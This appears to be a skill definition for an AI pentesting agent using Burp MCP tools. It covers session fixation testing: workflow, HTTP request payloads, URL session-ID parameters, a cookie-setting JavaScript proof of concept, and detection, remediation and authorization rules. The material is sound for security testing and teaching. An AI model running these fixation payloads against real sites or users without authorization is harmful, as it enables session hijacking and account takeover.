---
skill: session-fixation
name: Session Fixation Testing
version: 1.0.0
category: authentication
severity: high
owasp: [A07:2021]
cwe: [CWE-384, CWE-613]
tags: [vapt, auth, session, fixation, cookie]
mcp_tools: [send_http1_request, get_proxy_history, get_sitemap, set_active_editor_contents]
inputs: [target, login_endpoint, session_cookie_name, test_user]
outputs: [findings.json, poc/, evidence/]
---

# Session Fixation

## Purpose
Detect session fixation — where an attacker can set or predict the
victim's session identifier before login, then hijack the session
after the victim authenticates because the server does not rotate
the session ID on login.

## When to Use
- Login endpoint (any auth).
- SSO / OAuth flows.
- "Remember me" flows.
- Any flow where a session cookie exists before login.
- Password reset flows.
- Endpoints that accept a session ID in URL/query/body.

## Preconditions & Signals
- Session cookie exists before login (anonymous session).
- Session ID is in URL (classic fixation).
- Server accepts a session ID from a query param (`?sid=...`).
- Login does not change the session cookie value.
- Login does not invalidate the pre-login session.
- Session ID is predictable (see `28-predictable-session-tokens`).

## Agent Workflow
1. **Capture pre-login session** — send a request to a page that sets
   a session cookie (homepage, login page). Capture `Set-Cookie`.
2. **Capture post-login session** — log in with the same client; capture
   `Set-Cookie` after login.
3. **Compare**: does the session ID change on login?
   - Changed → session fixation likely defended.
   - Unchanged → potential session fixation.
4. **Test attacker-controlled session ID** — can the attacker set the
   session ID via:
   - `Cookie: session=ATTACKER_ID`
   - `?sid=ATTACKER_ID`
   - `?sessionid=ATTACKER_ID`
   - `?JSESSIONID=ATTACKER_ID`
   - POST body `sessionid=ATTACKER_ID`
   - `Set-Cookie` from a subdomain
   - Referer (if URL-rewriting)
5. **Cross-user test**:
   - Browser A (attacker): obtain a session ID `S1`.
   - Browser B (victim): set `S1` via cookie (or URL), log in.
   - Browser A: use `S1` to access authenticated resource.
   - If it works → session fixation confirmed.
6. **Cross-browser / cross-device** — same as above with different
   `User-Agent`.
7. **Test session rotation on privilege change**:
   - Login → session A.
   - Change password → session B (should differ).
   - Enable MFA → session C (should differ).
8. **Test session rotation on MFA**:
   - Login step 1 (password) → session A.
   - MFA step 2 → session B (should differ).
9. **Test URL-based session ID** (classic):
   - Does the app rewrite URLs with `;jsessionid=...`?
   - Is the session ID in URL logged, shared via Referer, or in
     browser history?
10. **Test `window.name` / `localStorage` fixation**:
    - Does the app store session ID in `localStorage`?
    - Can an attacker-set `localStorage` value be used?
11. **Test "remember me" fixation**:
    - Capture "remember me" token before login.
    - Log in.
    - Does the "remember me" token change? (should)
12. **Confirm** — demonstrate attacker accessing the victim's
    authenticated session.
13. **Evidence** — pre/post cookies, cross-browser PoC, authenticated
    resource access proof.

## Payload Library

**Cookie-based fixation**
```http
GET /login HTTP/1.1
Host: target.example
Cookie: session=ATTACKER_CONTROLLED_SESSION_ID
```
After login:
```http
GET /dashboard HTTP/1.1
Host: target.example
Cookie: session=ATTACKER_CONTROLLED_SESSION_ID
```
If 200 dashboard → fixation.

**URL-based fixation (classic)**
```
https://target.example/login;jsessionid=ATTACKER_ID
https://target.example/login?sessionid=ATTACKER_ID
https://target.example/login?JSESSIONID=ATTACKER_ID
https://target.example/login?sid=ATTACKER_ID
https://target.example/login?session=ATTACKER_ID
https://target.example/login?PHPSESSID=ATTACKER_ID
https://target.example/login?ASP.NET_SessionId=ATTACKER_ID
```

**URL-based fixation — path parameter**
```
https://target.example/login;jsessionid=ATTACKER_ID
https://target.example/login;PHPSESSID=ATTACKER_ID
```

**POST body fixation**
```http
POST /login HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=victim&password=...&sessionid=ATTACKER_ID
```

**Header-based fixation**
```http
X-Session-ID: ATTACKER_ID
X-Session: ATTACKER_ID
```

**Pre-login cookie capture**
```http
GET / HTTP/1.1
Host: target.example
```
Response:
```http
HTTP/1.1 200 OK
Set-Cookie: session=XYZ; Path=/; HttpOnly; Secure
```

**Post-login cookie capture**
```http
POST /login HTTP/1.1
Host: target.example
Cookie: session=XYZ
Content-Type: application/json

{"username":"test@target.example","password":"..."}
```
Response:
```http
HTTP/1.1 200 OK
Set-Cookie: session=XYZ; Path=/; HttpOnly; Secure
```
(If `XYZ` unchanged → session fixation.)

**Correct rotation expectation**
```
Pre-login:  Set-Cookie: session=ANON_SESSION
Post-login: Set-Cookie: session=NEW_SESSION   (should differ)
```

**Cross-browser PoC — attacker side (browser A)**
```
1. Attacker opens https://target.example/login
2. Attacker captures session cookie (via DevTools)
3. Attacker sends link to victim:
   https://target.example/login?sessionid=ATTACKER_SESSION
   (or instructions to set cookie via a hosted page on a subdomain)
```

**Cross-browser PoC — victim side (browser B)**
```html
<!-- Attacker hosts this on attacker.example, or exploits a subdomain
     of target.example to set a cookie for the parent domain. -->
<script>
document.cookie = 'session=ATTACKER_SESSION; path=/; domain=.target.example';
location = 'https://target.example/login';
</script>
```
Victim visits, cookie is set, victim logs in, attacker's session
becomes authenticated.

**Attacker hijack after victim login**
```http
GET /dashboard HTTP/1.1
Host: target.example
Cookie: session=ATTACKER_SESSION
```
If authenticated → session fixation confirmed.

**Cookie domain/path manipulation**
```
Cookie: session=ATTACKER_SESSION; domain=target.example; path=/
```
If server accepts → subdomain cookie fixation.

**MFA pre-login session fixation**
```
1. Attacker: POST /login with attacker credentials -> session A
2. Victim:  POST /login with victim credentials, then MFA -> session B
3. If session A becomes victim-authenticated -> fixation
```

**Password reset fixation**
```
1. Attacker: trigger reset, capture anonymous session A
2. Victim:   use reset link with session A
3. If session A becomes authenticated -> fixation
```

**Remember-me fixation**
```
1. Attacker: set remember-me cookie to known value
2. Victim:   log in with remember-me
3. If cookie unchanged -> remember-me fixation
```

**Session ID in Referer**
```
1. Victim visits target.example/page;jsessionid=ATTACKER_ID
2. Page loads external resource (analytics, CDN)
3. Referer header contains session ID
4. Attacker observes Referer -> gets authenticated session ID
```

**Session ID in browser history**
```
1. Victim visits target.example/page;jsessionid=ATTACKER_ID
2. Session ID in browser history
3. Attacker with local access reads history
```

**localStorage fixation**
```
1. Attacker hosts page that sets localStorage for target.example
   (not possible cross-origin directly; possible via XSS)
2. Victim visits target.example
3. If target reads localStorage as session ID -> fixation via XSS
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Session ID unchanged after login | Session fixation confirmed |
| Pre-login session becomes authenticated | Confirmed, high impact |
| URL-based session ID accepted | Classic fixation |
| Cookie from URL accepted | Confirmed |
| Session rotated on login | Defended |
| Session rotated on privilege change | Defended |
| Session ID in URL | Weak (Referer/history leak) |
| Session ID in localStorage | Weak (XSS leak) |

## False Positives
- Session cookie set only after login (no pre-login session) → not
  applicable.
- Session rotates correctly → defended.
- Session ID is CSPRNG but unchanged → still fixation if attacker
  can set it (unlikely if CSPRNG and no URL control).
- URL-based session ID in internal-only path → lower risk.
- Cookie is `SameSite=Strict` and cross-domain attack fails → mitigates.

## Burp MCP Hooks
- `get_proxy_history` to capture pre-login and post-login
  `Set-Cookie` headers.
- `send_http1_request` with crafted `Cookie` header or `?sid=...`.
- `set_active_editor_contents` for crafting raw requests with custom
  cookies.
- `get_sitemap` for login and post-login endpoints.
- Use two client contexts (two cookie jars) — one as attacker, one as
  victim; verify victim session becomes accessible from attacker
  context.

## Reporting
Endpoint, pre-login session ID, post-login session ID, rotation status,
fixation type (cookie/URL/POST/header), PoC, impact (session hijack,
account takeover), CVSS.

## Remediation
- Rotate session ID on login (generate new CSPRNG session ID).
- Rotate on privilege change (password change, MFA enable, role change).
- Invalidate old session on login.
- Do not accept session ID from URL (disable URL rewriting).
- Do not accept session ID from POST body or custom headers.
- Set `SameSite=Lax` or `Strict` on session cookie.
- Set `HttpOnly` and `Secure`.
- Do not store session ID in `localStorage` or URL.
- Use `__Host-` prefix for session cookie (forces `Path=/`, no
  `Domain`, `Secure`).
- Regenerate CSRF token on session rotation.

## Safety & Rules
- Authorized scope only.
- Use test accounts only.
- Do not hijack real user sessions.
- Do not set cookies on the target domain from a PoC hosted elsewhere
  (except via a subdomain you control, and only with authorization).
- Do not persist fixed sessions.
- Clean up test sessions.
- Log every request.

## References
- OWASP: "Session Fixation"
- CWE-384 / CWE-613
- OWASP ASVS V3.2.2
- PortSwigger: "Session fixation"